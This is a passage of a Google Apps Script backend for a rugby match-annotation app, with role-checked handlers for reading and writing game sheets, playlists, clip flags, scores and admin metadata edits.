      const trji = col('tries json');
      const yli  = col('youtube link');
      const games = values.slice(1)
        .map(row => ({
          name:        row[ni]  || '',
          team1:       t1i  >= 0 ? row[t1i]  : '',
          team2:       t2i  >= 0 ? row[t2i]  : '',
          score1:      s1i  >= 0 ? Number(row[s1i])  : 0,
          score2:      s2i  >= 0 ? Number(row[s2i])  : 0,
          timeSeconds: tsi  >= 0 ? Number(row[tsi])  : 0,
          updatedAt:   uai  >= 0 ? row[uai]  : '',
          poss1:       po1i >= 0 ? Number(row[po1i]) : 0,
          poss2:       po2i >= 0 ? Number(row[po2i]) : 0,
          comps1:      cm1i >= 0 ? Number(row[cm1i]) : 0,
          comps2:      cm2i >= 0 ? Number(row[cm2i]) : 0,
          finished:    fini >= 0 ? row[fini] === 'true' : false,
          tries:       trji >= 0 && row[trji] ? (() => { try { return JSON.parse(row[trji]); } catch(e) { return []; } })() : [],
          youtubelink: yli  >= 0 ? row[yli]  : '',
        }))
        .filter(g => g.name);
      return json({ ok: true, games });
    }

    const auth = authFor(e.parameter.secret);
    if (!auth) {
      return json({ ok: false, error: 'Unauthorized' });
    }
    if (auth.role === 'tester' && !TESTER_ACTIONS.has(e.parameter.action)) {
      return json({ ok: false, error: 'Not available for this account.' });
    }

    // action=version → live spreadsheet-modified timestamp (never cached server-side).
    // Clients use this to skip the heavy action=all / action=list refetches when nothing changed.
    if (e.parameter.action === 'version') {
      return json({ ok: true, version: getSheetVersion() });
    }

    // action=whoami → return the role/group for the supplied secret. Used by
    // index.html to validate a cached password against the authoritative _groups
    // sheet (replacing a stale hardcoded password map).
    if (e.parameter.action === 'whoami') {
      return json({ ok: true, role: auth.role, group: auth.group });
    }

    // action=playlists → the caller's own saved playlists. Never cached, and
    // deliberately above the cacheKeySuffix line below: a playlist changes no
    // game data, so it must not ride on the version-keyed game cache.
    if (e.parameter.action === 'playlists') {
      const mine = readPlaylists()
        .filter(p => p.owner === String(e.parameter.secret))
        .map(p => ({ id: p.id, name: p.name, note: p.note, refs: p.refs, updated: p.updated }));
      return json({ ok: true, playlists: mine });
    }

    // action=leaderboard → per-player Viewer Game totals. Any signed-in role,
    // testers included; never cached, the tab is small.
    if (e.parameter.action === 'leaderboard') {
      return json(Object.assign({ ok: true }, buildLeaderboard()));
    }

    // action=list_flags → every Viewer Game flag, newest last (admin only, never cached).
    if (e.parameter.action === 'list_flags') {
      if (auth.role !== 'admin') return json({ ok: false, error: 'Admin access required.' });
      return json({ ok: true, flags: readFlags() });
    }

    // action=admin_sheet → raw grid (headers + data rows) of a control sheet,
    // for the admin sheet editor. Admin only; never cached (always live).
    if (e.parameter.action === 'admin_sheet') {
      if (auth.role !== 'admin') return json({ ok: false, error: 'Admin access required.' });
      const name = e.parameter.name;
      if (ADMIN_SHEETS.indexOf(name) < 0) return json({ ok: false, error: 'Sheet not editable.' });
      const sheet = SpreadsheetApp.openById(CONTROL_SHEET_ID).getSheetByName(name);
      if (!sheet) return json({ ok: true, name, headers: [], rows: [] });
      const values = sheet.getDataRange().getDisplayValues();
      return json({ ok: true, name, headers: values[0] || [], rows: values.slice(1) });
    }

    // action=admin_stale_sheets → game-data tabs in SHEET_ID that have no matching
    // _metadata row (orphans left behind when a metadata row is deleted). They're
    // invisible in the games list (which is metadata-driven) but still take up
    // space, so surface them for cleanup. Admin only; never cached.
    if (e.parameter.action === 'admin_stale_sheets') {
      if (auth.role !== 'admin') return json({ ok: false, error: 'Admin access required.' });
      const meta = getMetadata();
      const ss   = SpreadsheetApp.openById(SHEET_ID);
      const stale = ss.getSheets()
        .filter(sh => !Object.prototype.hasOwnProperty.call(meta, sh.getName()))
        .map(sh => ({ name: sh.getName(), rows: Math.max(0, sh.getLastRow() - 1) }));
      return json({ ok: true, stale });
    }

    // Cache key suffix: include version + caller's role/group so writes auto-invalidate
    // (version bumps on cacheClear) and group A never sees group B's cached payload.
    const cacheKeySuffix = ':v' + getSheetVersion() + ':' + (auth.role === 'admin' ? '*admin' : auth.role === 'tester' ? '*tester' : (auth.group || '*nogroup'));

    // have=<version>: the client's copy is from this version, so answer
    // "unchanged" instead of the data — the version check and the fetch in one
    // round trip. Any other version gets the full response as before.
    const have = e.parameter.have;
    if (have && !e.parameter.fresh && String(have) === String(getSheetVersion()) &&
        (e.parameter.action === 'all' || e.parameter.action === 'list' || (!e.parameter.action && e.parameter.sheetName))) {
      return json({ ok: true, version: getSheetVersion(), unchanged: true });
    }

    // action=list → sheet names + metadata for each game
    if (e.parameter.action === 'list') {
      const key = 'list' + cacheKeySuffix;
      // fresh=1 (the picker's refresh button) reads _metadata even on a hit,
      // so a hand edit shows up without waiting on the version to move.
      const hit = e.parameter.fresh ? null : cacheGet(key);
      if (hit) return rawJson(hit);

      const version = getSheetVersion();
      const meta    = getMetadata();
      const sheets  = Object.entries(meta)
        .filter(([_, m]) => canSeeGame(auth, m))
        .map(([name, m]) => ({ name, ...m }));
      const result  = JSON.stringify({ ok: true, version, sheets });
      cachePut(key, result, VERSIONED_TTL);
      return rawJson(result);
    }

    // action=all → every row from every game sheet listed in _metadata, metadata columns appended
    if (e.parameter.action === 'all') {
      const key = 'all' + cacheKeySuffix;
      const hit = e.parameter.fresh && auth.role === 'admin' ? null : cacheGet(key);
      if (hit) return rawJson(hit);

      const version = getSheetVersion();
      const meta    = getMetadataCached(version);
      const ss     = SpreadsheetApp.openById(SHEET_ID);
      const allowed = new Set(Object.keys(meta).filter(name => canSeeGame(auth, meta[name])));
      const sheets = ss.getSheets().filter(s => allowed.has(s.getName()));
      const allRows = [];

      // Always emit a canonical header regardless of each sheet's column order
      allRows.push([...HEADERS, 'Game', ...META_COLS]);

      // Each game's rows, mapped to HEADERS — see gameBlocks for where they
      // come from. fresh=1 (admins) re-reads every tab.
      const blocks = gameBlocks(sheets, new Set(Object.keys(meta)), !!e.parameter.fresh && auth.role === 'admin');

      for (const sheet of sheets) {
        const name = sheet.getName();
        const block = blocks[name] || [];
        if (!block.length) continue;
        // Game details come from _metadata at read time, so a renamed team or
        // a new competition never needs the rows re-read.
        const m = meta[name] || {};
        const metaValues = [m.team1 || '', m.team2 || '', m.competition || '', m.year || '', m.division || '', m.video || '', m.analyzable || '', m.id || ''];
        block.forEach(row => allRows.push([...row, name, ...metaValues]));
      }

      const result = JSON.stringify({ ok: true, version, rows: allRows });
      cachePut(key, result, VERSIONED_TTL);
      return rawJson(result);
    }

    const sheetName = e.parameter.sheetName;
    if (!sheetName) {
      return json({ ok: false, error: 'Missing sheetName parameter' });
    }

    // One game. Who may see it is checked against _metadata (cached by data
    // version) on every request; its rows are cached by the game's own
    // revision, so a push to another game doesn't throw them away. The
    // response is put together each time so its `version` is always current —
    // clients compare it to decide whether their copy is up to date.
    const version = getSheetVersion();   // capture BEFORE reading data
    const meta    = getMetadataCached(version);
    if (!canSeeGame(auth, meta[sheetName])) {
      return json({ ok: false, error: `Tab "${sheetName}" not found.` });
    }
    const sheetKey = 'sheet:' + sheetName + ':r' + (gameRevs()[sheetName] || '0');
    let rowsJson = cacheGet(sheetKey);
    if (rowsJson == null) {
      const sheet = SpreadsheetApp.openById(SHEET_ID).getSheetByName(sheetName);
      if (!sheet) return json({ ok: false, error: `Tab "${sheetName}" not found.` });
      // getDisplayValues avoids Date-object conversion on time-formatted cells
      rowsJson = JSON.stringify(sheet.getDataRange().getDisplayValues());
      cachePut(sheetKey, rowsJson, BLOCK_TTL);
    }
    return rawJson('{"ok":true,"version":' + JSON.stringify(version) + ',"rows":' + rowsJson +
                   ',"meta":' + JSON.stringify(meta[sheetName] || {}) + '}');

  } catch (err) {
    return json({ ok: false, error: err.toString() });
  }
}

// ── POST — write rows to a tab ─────────────────────────────────
function doPost(e) {
  try {
    const data = JSON.parse(e.postData.contents);

    const auth = authFor(data.secret);
    if (!auth) {
      return json({ ok: false, error: 'Unauthorized' });
    }
    if (auth.role === 'tester' && !TESTER_WRITES.has(data.action)) return json({ ok: false, error: 'Not available for this account.' });
    // Non-admin writers have their group auto-stamped onto the game's metadata
    // row (lazily creating the row + Groups column as needed). Admins skip this
    // — they should set Groups explicitly via backfill.
    const callerGroup = auth.role === 'admin' ? '' : (auth.group || '');

    // action=save_flag → log a clip as unusable / wrong answer. Any signed-in
    // role may flag (a tester's only write). Append-only: the caller's secret is
    // never stored, only their group and role, and the game must be one they can
    // see so a flag can't name arbitrary tabs.
    if (data.action === 'save_flag') {
      const reason = String(data.reason || '');
      if (!FLAG_REASONS.has(reason)) return json({ ok: false, error: 'Unknown flag reason.' });
      const game = String(data.game || '');
      if (!game || !canSeeGame(auth, getMetadata()[game])) return json({ ok: false, error: 'Game not found.' });
      const secs = Number(data.gameSecs);
      if (!isFinite(secs) || secs < 0) return json({ ok: false, error: 'Bad event time.' });
      const cut = v => sheetSafe(String(v == null ? '' : v).trim().slice(0, FLAG_MAX_LEN));
      const proposed = cut(data.proposedAnswer);
      if (reason === 'wrong_answer' && !proposed) return json({ ok: false, error: 'Pick the answer you think is right.' });
      const id = Utilities.getUuid();
      const row = [id, new Date().toISOString(), auth.group || '', auth.role, game, cut(data.time), String(secs),
        cut(data.eventType), cut(data.eventName), cut(data.question), reason, cut(data.currentAnswer),
        reason === 'wrong_answer' ? proposed : '', cut(data.comment), 'open', ''];
      const sh = flagsSheet();
      const r = sh.getLastRow() + 1;
      sh.getRange(r, 1, 1, row.length).setNumberFormat('@').setValues([row]);
      return json({ ok: true, id });
    }

    // action=save_score → log one finished run. Any signed-in role. The client
    // reports its own result, so the checks are sanity limits, not proof: whole
    // numbers, correct <= total <= SCORE_MAX_TOTAL. The caller's secret is never stored.
    if (data.action === 'save_score') {
      const correct = Number(data.correct), total = Number(data.total);
      if (!Number.isInteger(correct) || !Number.isInteger(total) || total < 1 || total > SCORE_MAX_TOTAL || correct < 0 || correct > total) {
        return json({ ok: false, error: 'Bad score.' });
      }
      const player = String(data.player == null ? '' : data.player).replace(/\s+/g, ' ').trim().slice(0, 30);
      if (!player) return json({ ok: false, error: 'A score needs a player name.' });
      const cut = v => sheetSafe(String(v == null ? '' : v).trim().slice(0, 100));
      const num = v => { const n = parseInt(v, 10); return isFinite(n) ? String(Math.min(120, Math.max(0, n))) : ''; };
      const row = [Utilities.getUuid(), new Date().toISOString(), sheetSafe(player), auth.group || '', auth.role,
        String(correct), String(total), cut(data.types), num(data.pre), num(data.post)];
      const sh = scoresSheet();
      sh.getRange(sh.getLastRow() + 1, 1, 1, row.length).setNumberFormat('@').setValues([row]);
      return json({ ok: true });
    }

    // action=update_flag_status → admin marks a flag open / resolved / dismissed.
    // Rows are never deleted, so the row index found here stays valid.
    if (data.action === 'update_flag_status') {
      if (auth.role !== 'admin') return json({ ok: false, error: 'Admin access required.' });
      const status = String(data.status || '');
      if (!FLAG_STATUSES.has(status)) return json({ ok: false, error: 'Unknown status.' });
      const f = readFlags().find(x => x['Flag Id'] === String(data.id || ''));
      if (!f) return json({ ok: false, error: 'Flag not found.' });
      flagsSheet().getRange(f.row, FLAG_HEADERS.indexOf('Status') + 1, 1, 2)
        .setNumberFormat('@').setValues([[status, status === 'open' ? '' : new Date().toISOString()]]);
      return json({ ok: true });
    }

    // action=save_playlist → create, or replace one the caller owns. Any role
    // may own playlists, viewer included: a viewer is exactly the person
    // building a teaching set, and a playlist grants no access to anything — a
    // ref only resolves against events the caller could already see.
    //
    // No bumpVersion(): a playlist changes no game data, and bumping would make
    // every client refetch the heavy action=all payload for nothing.
    if (data.action === 'save_playlist') {
      // Truncated, not rejected — see PLAYLIST_MAX_FIELD_LEN. The empty check
      // runs on the trimmed name before the cap so an all-whitespace name
      // still gets the normal "needs a name" message rather than a silent
      // truncation to nothing.
      const name = String(data.name == null ? '' : data.name).trim().slice(0, PLAYLIST_MAX_FIELD_LEN);
      if (!name) return json({ ok: false, error: 'A playlist needs a name.' });
      // A non-array refs (e.g. a bare string) is treated as no refs rather than
      // fed to .map, which would throw and surface as a raw exception instead
      // of a normal error response. Newlines are stripped per-ref (not just
      // trimmed) because refs are joined with '\n' into one cell on write and
      // split on '\n' on read — an embedded newline would otherwise silently
      // become two entries the next time this playlist is read.
      const refs = (Array.isArray(data.refs) ? data.refs : [])
        .map(r => String(r).replace(/[\r\n]+/g, '').trim())
        .filter(Boolean);
      if (refs.length > PLAYLIST_MAX_REFS) {
        return json({ ok: false, error: 'A playlist holds at most ' + PLAYLIST_MAX_REFS + ' events.' });
      }
      if (!refs.every(validPlaylistRef)) {
        return json({ ok: false, error: 'A playlist event reference is malformed.' });
      }
      const note    = String(data.note == null ? '' : data.note).trim().slice(0, PLAYLIST_MAX_FIELD_LEN);
      const updated = new Date().toISOString();
      // Sanitised at the point of writing, not at the point of reading, so a
      // row can never hold a live formula in the first place. The refs are
      // joined into ONE cell, so it is the joined string that decides whether
      // the cell is a formula — sanitising each ref separately would leave the
      // first one deciding for all of them.
      const cells = { name: sheetSafe(name), note: sheetSafe(note), refs: sheetSafe(refs.join('\n')) };
      if (data.id) {
        // Locked: the row index comes from ownedPlaylist and is used by
        // setValues a few lines later, so both must run under the same lock
        // withPlaylistLock takes — see its comment.
        return withPlaylistLock(() => {
          const sh    = playlistsSheet();
          const owned = ownedPlaylist(data.secret, data.id);
          // A miss is reported rather than silently creating a second row — the
          // client asked to replace something specific.
          if (!owned) return json({ ok: false, error: 'Playlist not found.' });
          sh.getRange(owned.row, 1, 1, PLAYLIST_HEADERS.length)
            .setValues([[owned.id, owned.owner, cells.name, cells.note, cells.refs, updated]]);
          return json({ ok: true, id: owned.id });
        });
      }
      // A brand-new row has no prior index to race on, so it appends unlocked.
      // The count check races the same way — a generous soft cap, not a hard
      // boundary — which is fine: it exists to stop one account from growing
      // the shared tab without limit, not to be exact under concurrent taps.
      const owner = String(data.secret);
      const ownedCount = readPlaylists().filter(p => p.owner === owner).length;
      if (ownedCount >= PLAYLIST_MAX_PER_OWNER) {
        return json({ ok: false, error: 'An account holds at most ' + PLAYLIST_MAX_PER_OWNER + ' playlists.' });
      }
      const id = Utilities.getUuid();
      playlistsSheet().appendRow([id, owner, cells.name, cells.note, cells.refs, updated]);
      return json({ ok: true, id: id });
    }

    // action=delete_playlist → remove one the caller owns. Locked for the same
    // reason as the save_playlist id branch: the row index is read here and
    // deleteRow acts on it a moment later.
    if (data.action === 'delete_playlist') {
      return withPlaylistLock(() => {
        const owned = ownedPlaylist(data.secret, data.id);
        if (!owned) return json({ ok: false, error: 'Playlist not found.' });
        playlistsSheet().deleteRow(owned.row);
        return json({ ok: true });
      });
    }

    // action=update_rows → update Name/Comment/Detail for specific rows (admin only)
    if (data.action === 'update_rows') {
      if (!isAdminSecret(data.secret)) return json({ ok: false, error: 'Admin access required.' });
      let updated = 0;
      for (const change of (data.changes || [])) {
        const match = (change.row != null || change.matchType != null || change.matchName != null)
          ? { row: Number(change.row) || 0, type: change.matchType, name: change.matchName } : null;
        if (updateRow(change.sheetName, change.time, change.name, change.comment, change.strikeMove, change.detail, match)) { updated++; bumpGameRev(change.sheetName); }
      }
      [...new Set((data.changes || []).map(c => c.sheetName))].forEach(n => warmGame(n));
      cacheClear();
      return json({ ok: true, updated });
    }

    // action=backfill_youtube → write YouTube links into a game tab. Staff may
    // do this for games in their own group; admins for any game.
    if (data.action === 'backfill_youtube') {
      if (!data.sheetName) return json({ ok: false, error: 'Missing sheetName parameter' });
      if (!canEditGame(auth, data.sheetName)) return json({ ok: false, error: 'You can only edit games in your group.' });
      // Pass offsetSeconds through as-is (may be undefined → leave stored offset untouched).
      const updated = backfillYoutubeLink(data.sheetName, data.youtubeUrl, data.offsetSeconds);
      cacheClear();
      return json({ ok: true, updated });
    }

    // action=backfill_gcs → attach a GCS object path to a game. Staff may do this
    // for games in their own group; admins for any game. Empty string clears it.
    if (data.action === 'backfill_gcs') {
      if (!data.sheetName) return json({ ok: false, error: 'Missing sheetName parameter' });
      if (!canEditGame(auth, data.sheetName)) return json({ ok: false, error: 'You can only edit games in your group.' });
      writeMeta(data.sheetName, { gcsObject: String(data.gcsObject || '').trim() });
      cacheClear();
      return json({ ok: true });
    }

    // action=backfill_groups → set the full Groups list for a game (admin only —
    // Groups control access, so staff must not be able to change visibility).
    // Empty list / empty string is valid — removes all groups (admin-only visibility).
    if (data.action === 'backfill_groups') {
      if (!isAdminSecret(data.secret)) return json({ ok: false, error: 'Admin access required.' });
      if (!data.sheetName) return json({ ok: false, error: 'Missing sheetName parameter' });
      const groups = String(data.groups || '').trim().split(/\s+/).filter(Boolean);
      writeMeta(data.sheetName, { groups });
      cacheClear();
      return json({ ok: true });
    }

    // action=backfill_comment → write a free-form game comment (staff + admin).
    // Empty string is valid — used to clear the comment.
    if (data.action === 'backfill_comment') {
      if (auth.role !== 'staff' && auth.role !== 'admin') return json({ ok: false, error: 'Staff access required.' });
      if (!data.sheetName) return json({ ok: false, error: 'Missing sheetName parameter' });
      writeMeta(data.sheetName, { comment: String(data.comment == null ? '' : data.comment) });
      cacheClear();
      return json({ ok: true });
    }

    // ── Admin sheet editor (admin only) ──────────────────────────
    // Edit individual cells / add / delete rows in a control sheet
    // (_groups, _metadata, _live). Every path calls cacheClear() so the change
    // propagates site-wide immediately — unlike a manual edit in the Sheets UI,
    // which only invalidates caches if the onMetadataEdit trigger is installed.
    function adminSheet(name) {
      if (ADMIN_SHEETS.indexOf(name) < 0) return null;
      return SpreadsheetApp.openById(CONTROL_SHEET_ID).getSheetByName(name);
    }

    if (data.action === 'admin_set_cell') {
      if (!isAdminSecret(data.secret)) return json({ ok: false, error: 'Admin access required.' });
      const sheet = adminSheet(data.sheet);
      if (!sheet) return json({ ok: false, error: 'Sheet not editable.' });
      const r = Number(data.row), c = Number(data.col); // 0-based data coords (row excludes header)
      if (!(r >= 0) || !(c >= 0)) return json({ ok: false, error: 'Bad cell coordinates.' });
      sheet.getRange(r + 2, c + 1).setValue(data.value == null ? '' : data.value);
      cacheClear();
      if (data.sheet === GROUPS_SHEET) clearGroupsCache();
      return json({ ok: true });
    }

    if (data.action === 'admin_add_row') {
      if (!isAdminSecret(data.secret)) return json({ ok: false, error: 'Admin access required.' });
      const sheet = adminSheet(data.sheet);
      if (!sheet) return json({ ok: false, error: 'Sheet not editable.' });
      const width = Math.max(sheet.getLastColumn(), 1);
      const row = [];
      for (let i = 0; i < width; i++) row.push((data.values && data.values[i] != null) ? data.values[i] : '');
      sheet.appendRow(row);
      cacheClear();
      if (data.sheet === GROUPS_SHEET) clearGroupsCache();
      return json({ ok: true, row: sheet.getLastRow() - 2 }); // 0-based data index of the new row
    }

    if (data.action === 'admin_delete_row') {
      if (!isAdminSecret(data.secret)) return json({ ok: false, error: 'Admin access required.' });
      const sheet = adminSheet(data.sheet);
      if (!sheet) return json({ ok: false, error: 'Sheet not editable.' });
      const r = Number(data.row);
      if (!(r >= 0)) return json({ ok: false, error: 'Bad row index.' });
      sheet.deleteRow(r + 2);
      cacheClear();
      if (data.sheet === GROUPS_SHEET) clearGroupsCache();
      return json({ ok: true });
    }

    // action=admin_delete_sheet → delete a stale game-data tab (one with no
    // _metadata row). Guarded to stale tabs only, so an active game's data can't
    // be nuked here — deleting a live game is a separate, deliberate flow. Also
    // clears the tab's creator token and finalises any leftover _live row.
    if (data.action === 'admin_delete_sheet') {
      if (!isAdminSecret(data.secret)) return json({ ok: false, error: 'Admin access required.' });
      const name = data.name;
      if (!name) return json({ ok: false, error: 'Missing sheet name.' });
      if (Object.prototype.hasOwnProperty.call(getMetadata(), name)) {
        return json({ ok: false, error: 'Sheet is not stale (it has a _metadata row).' });
      }
      const ss    = SpreadsheetApp.openById(SHEET_ID);
      const sheet = ss.getSheetByName(name);
      if (!sheet) return json({ ok: false, error: 'Sheet not found.' });
      if (ss.getSheets().length <= 1) return json({ ok: false, error: 'Cannot delete the only tab in the spreadsheet.' });
      ss.deleteSheet(sheet);
      bumpGameRev(name);
      setCreatorToken(name, ''); // drop leftover ownership token
      clearLiveRow(name);        // finalise any stray live row (no-op if absent)
      cacheClear();
      return json({ ok: true });
    }

    // action=live_update → upsert a row in _live
    if (data.action === 'live_update') {
      writeLiveRow(data.sheetName, data.team1, data.team2, data.score1, data.score2, data.timeSeconds, data.poss1, data.poss2, data.comps1, data.comps2, data.triesJson, data.youtubelink);
      // Ensure the caller's group is on the game's metadata row. writeMeta has
      // a fast no-op path for pure addGroup calls when the group is already
      // present, so high-frequency live_update calls don't repeatedly write.
      // Stamping a group onto the metadata row changes what canSeeGame lets
      // that group see, which changes what action=list and action=all return.
      // Without clearing, clients that skip the big refetch on an unchanged
      // version would not see the newly visible game until some unrelated
      // write happened to bump it. Only on a real write — writeMeta returns
      // false when the group is already there, which is every heartbeat after
      // the first.
      if (callerGroup && writeMeta(data.sheetName, { addGroup: callerGroup })) cacheClear();
      return json({ ok: true });
    }

    // action=live_clear → remove a row from _live
    if (data.action === 'live_clear') {
      clearLiveRow(data.sheetName);
      return json({ ok: true });
    }

    const ss    = SpreadsheetApp.openById(SHEET_ID);
    const sheet = ss.getSheetByName(data.sheetName);

    if (sheet) {
      // A push carrying the same creatorToken that first created this tab is
      // allowed to overwrite it — this lets the field annotator push the same
      // (newly-created) game repeatedly from one device without admin override.
      const ownsTab = data.creatorToken && getCreatorToken(data.sheetName) === data.creatorToken;
      if (!ownsTab) {
        if (!data.override) {
          // Echo the game's groups so the client can decide whether to offer the
          // Override button (admins always; staff only for their own group).
          const meta = getMetadata()[data.sheetName];
          return json({ ok: false, error: `Tab "${data.sheetName}" already exists.`, tabExists: true, tabGroups: (meta && meta.groups) || [] });
        }
        if (!canOverrideGame(auth, data.sheetName)) {
          return json({ ok: false, error: 'You can only override games in your group. Admin access is required otherwise.' });
        }
      }
      ss.deleteSheet(sheet);
    }

    const newSheet = ss.insertSheet(data.sheetName);
    // Record (or refresh) which token owns this tab so subsequent pushes from
    // the same session can overwrite it. Admin overrides without a token clear
    // any prior ownership.
    setCreatorToken(data.sheetName, data.creatorToken || '');
    newSheet.appendRow(HEADERS);

    const rows = data.rows;
    if (rows && rows.length > 0) {
      newSheet.getRange(newSheet.getLastRow() + 1, 1, rows.length, rows[0].length)
              .setValues(rows);
    }
    bumpGameRev(data.sheetName);
    warmGame(data.sheetName, newSheet);

    // Stamp the caller's group onto the new metadata row (non-admin writes only).
    const metaToWrite = data.meta || {};
    if (callerGroup) metaToWrite.addGroup = callerGroup;
    if (Object.keys(metaToWrite).length) writeMeta(data.sheetName, metaToWrite);

    cacheClear(); // invalidate list + all caches after any write

    // Echo the group we stamped so the client can confirm attribution.
    return json({ ok: true, appended: rows ? rows.length : 0, group: callerGroup });

  } catch (err) {
    return json({ ok: false, error: err.toString() });
  }
}

// ── Write / upsert a row in _metadata ──────────────────────────
// If a row for sheetName already exists → overwrite it.
// If not → append to the bottom. No extra password needed here
// because the caller has already passed the override check above.
function writeMeta(sheetName, meta) {
  const ss = SpreadsheetApp.openById(CONTROL_SHEET_ID);
  let sheet = ss.getSheetByName(METADATA_SHEET);
  if (!sheet) {
    sheet = ss.insertSheet(METADATA_SHEET);
    sheet.appendRow(['Sheet Name', 'Team 1', 'Team 2', 'Competition', 'Year', 'Division', 'Video Name', 'Analyzable', 'Youtube Link', 'ID']);
  }

  const values  = sheet.getDataRange().getValues();
  const headers = values[0].map(h => String(h).toLowerCase().trim());
  const col     = name => headers.indexOf(name); // returns -1 if missing

  const ni   = col('sheet name');
  const t1i  = col('team 1');
  const t2i  = col('team 2');
  const ci   = col('competition');
  const yi   = col('year');
  const di   = col('division');
  const vi   = col('video name');
  const ai   = col('analyzable');
  let yui    = col('youtube link');
  let idi    = col('id');
  let goi    = col('gcs object');
  let ggi    = col('groups');

  // Add 'Youtube Link' column if missing and we have a value to write
  if (yui < 0 && meta.youtubelink != null) {
    sheet.getRange(1, headers.length + 1).setValue('Youtube Link');
    headers.push('youtube link');
    yui = headers.length - 1;
    // Refresh values to include the new column in subsequent reads
    values.forEach(row => { while (row.length < headers.length) row.push(''); });
  }

  // Add 'ID' column if missing and we have a value to write
  if (idi < 0 && meta.id != null) {
    sheet.getRange(1, headers.length + 1).setValue('ID');
    headers.push('id');
    idi = headers.length - 1;
    values.forEach(row => { while (row.length < headers.length) row.push(''); });
  }

  // Add 'GCS Object' column lazily
  if (goi < 0 && meta.gcsObject != null) {
    sheet.getRange(1, headers.length + 1).setValue('GCS Object');
    headers.push('gcs object');
    goi = headers.length - 1;
    values.forEach(row => { while (row.length < headers.length) row.push(''); });
  }

  // Add 'Groups' column lazily — triggered by either a replace (meta.groups) or
  // an additive write (meta.addGroup).
  if (ggi < 0 && (meta.groups != null || meta.addGroup)) {
    sheet.getRange(1, headers.length + 1).setValue('Groups');
    headers.push('groups');
    ggi = headers.length - 1;
    values.forEach(row => { while (row.length < headers.length) row.push(''); });
  }

  let cmi = col('comment');
  if (cmi < 0 && meta.comment != null) {
    sheet.getRange(1, headers.length + 1).setValue('Comment');
    headers.push('comment');
    cmi = headers.length - 1;
    values.forEach(row => { while (row.length < headers.length) row.push(''); });
  }

  // Add 'Video Offset' column lazily (seconds added to game time → video time)
  let voi = col('video offset');
  if (voi < 0 && meta.videoOffset != null) {
    sheet.getRange(1, headers.length + 1).setValue('Video Offset');
    headers.push('video offset');
    voi = headers.length - 1;
    values.forEach(row => { while (row.length < headers.length) row.push(''); });
  }

  // Find existing row, if any
  const numCols = headers.length;
  let existingRow = -1;
  let existingData = null;
  for (let i = 1; i < values.length; i++) {
    if (ni >= 0 && values[i][ni] === sheetName) { existingRow = i + 1; existingData = values[i]; break; }
  }

  // Fast no-op short-circuit: a pure addGroup call (no other meta fields) where
  // the row already exists and the group is already listed. live_update fires
  // every event so we skip writes here aggressively.
  const isPureAddGroup = meta.addGroup && !Object.keys(meta).some(k => k !== 'addGroup' && meta[k] != null);
  if (isPureAddGroup && existingRow > 0 && ggi >= 0) {
    const cur = String(existingData[ggi] || '').trim().split(/\s+/).filter(Boolean);
    if (cur.indexOf(meta.addGroup) >= 0) return false;   // nothing changed
  }

  // Start from existing data (to preserve fields not in this update) or a blank row
  const row = existingData ? existingData.map(String) : Array(numCols).fill('');
  while (row.length < numCols) row.push('');

  // Only overwrite fields that are explicitly provided in meta
  if (ni  >= 0)                             row[ni]  = sheetName;
  if (t1i >= 0 && meta.team1       != null) row[t1i] = meta.team1;
  if (t2i >= 0 && meta.team2       != null) row[t2i] = meta.team2;
  if (ci  >= 0 && meta.competition != null) row[ci]  = meta.competition;
  if (yi  >= 0 && meta.year        != null) row[yi]  = meta.year;
  if (di  >= 0 && meta.division    != null) row[di]  = meta.division;
  if (vi  >= 0 && meta.video       != null) row[vi]  = meta.video;
  if (ai  >= 0 && meta.analyzable  != null) row[ai]  = meta.analyzable;
  if (yui >= 0 && meta.youtubelink != null) row[yui] = meta.youtubelink;
  if (idi >= 0 && meta.id          != null) row[idi] = meta.id;
  if (goi >= 0 && meta.gcsObject   != null) row[goi] = meta.gcsObject;
  if (cmi >= 0 && meta.comment     != null) row[cmi] = meta.comment;
  if (voi >= 0 && meta.videoOffset != null) row[voi] = meta.videoOffset;

  // Groups: `groups` replaces the cell wholesale; `addGroup` appends to whatever
  // is already there (de-duped). The two are independent — `groups` wins if both
  // are passed.
  if (ggi >= 0) {
    let groupList = String(row[ggi] || '').trim().split(/\s+/).filter(Boolean);
    if (Array.isArray(meta.groups)) {
      groupList = meta.groups.map(s => String(s).trim()).filter(Boolean);
    }
    if (meta.addGroup) {
      const g = String(meta.addGroup).trim();
      if (g && groupList.indexOf(g) < 0) groupList.push(g);
    }
    row[ggi] = groupList.join(' ');
  }

  if (existingRow > 0) {
    sheet.getRange(existingRow, 1, 1, numCols).setValues([row]);
  } else {
    sheet.appendRow(row);
  }
  // Callers use this to decide whether to invalidate caches. Returning false
  // from the no-op path above keeps live_update's 30-second heartbeat from
  // bumping the version on every beat.
  return true;
}

// ── One-time utility: create/backfill _metadata from tab names ─
// Run this once from the Apps Script editor (not exposed via HTTP).
// Tab name format expected: YEAR_DIVISION_COMPETITION_TEAM1_TEAM2
// e.g. 2025_m30_seniorscup_france_england
function backfillMetadata() {
  const gamesSS = SpreadsheetApp.openById(SHEET_ID);
  const ctrlSS  = SpreadsheetApp.openById(CONTROL_SHEET_ID);
  const sheets  = gamesSS.getSheets().map(s => s.getName());

  // Delete and recreate _metadata sheet in the control spreadsheet
  const existing = ctrlSS.getSheetByName(METADATA_SHEET);
  if (existing) ctrlSS.deleteSheet(existing);
  const meta = ctrlSS.insertSheet(METADATA_SHEET);

  const header = ['Sheet Name', 'Team 1', 'Team 2', 'Competition', 'Year', 'Division', 'Video Name'];
  meta.appendRow(header);

  sheets.forEach(name => {
    // Split on underscores; last two parts are team names, first is year,
    // second is division, everything in between is competition.
    const parts = name.split('_');
    if (parts.length < 5) {
      // Can't parse — add row with sheet name only so it's visible for manual fill
      meta.appendRow([name, '', '', '', '', '']);
      return;
    }
    const year        = parts[0];
    const division    = parts[1];
    const team1       = parts[parts.length - 2];
    const team2       = parts[parts.length - 1];
    const competition = parts.slice(2, parts.length - 2).join('_');
    meta.appendRow([name, team1, team2, competition, year, division]);
  });

  Logger.log('_metadata backfilled with ' + sheets.length + ' games.');
}

// ── Live game state helpers ─────────────────────────────────────
const LIVE_HEADERS = ['Sheet Name', 'Team 1', 'Team 2', 'Score 1', 'Score 2', 'Time Seconds', 'Updated At', 'Poss 1', 'Poss 2', 'Comps 1', 'Comps 2', 'Finished', 'Tries JSON', 'Youtube Link'];

function writeLiveRow(sheetName, team1, team2, score1, score2, timeSeconds, poss1, poss2, comps1, comps2, triesJson, youtubelink) {
  const ss = SpreadsheetApp.openById(CONTROL_SHEET_ID);
  let sheet = ss.getSheetByName(LIVE_SHEET);

  if (!sheet) {
    sheet = ss.insertSheet(LIVE_SHEET);
